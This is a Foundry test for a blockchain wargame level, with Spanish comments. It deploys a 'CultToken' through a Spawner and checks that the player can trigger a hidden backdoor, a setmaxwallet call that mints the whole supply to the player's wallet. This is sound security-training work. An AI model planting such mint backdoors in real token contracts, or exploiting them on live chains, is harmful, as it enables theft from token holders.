// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/Spawner.sol";
import "../src/levels/CultToken.sol";

// Verifica la cadena COMPLETA tal y como la monta la dApp:
// el Spawner despliega el token (owner = Spawner) y ejecuta el setup
// addTeamWallet(player); luego el jugador dispara el backdoor.
contract CultSpawnTest is Test {
    address player = address(0xBEEF);
    uint256 constant SUPPLY = 1000000000 * 10**9;

    function test_SpawnAndExploit() public {
        bytes memory initcode = type(CultToken).creationCode;
        bytes memory setup = abi.encodeWithSignature("addTeamWallet(address)", player);

        Spawner s = new Spawner(initcode, 0, setup, 0);
        CultToken level = CultToken(payable(vm.computeCreateAddress(address(s), 1)));

        // Estado tras el spawn: el owner es el Spawner, el jugador no tiene nada.
        assertEq(level.owner(), address(s), "owner debe ser el Spawner");
        assertEq(level.taxWallet(), player, "setup: jugador = taxWallet");
        assertEq(level.balanceOf(player), 0, "jugador empieza sin tokens");

        // Exploit del jugador (EOA).
        vm.prank(player, player);
        level.setmaxwallet(SUPPLY);

        assertGe(level.balanceOf(player), level.totalSupply(), "no acunamos el suministro");
    }
}
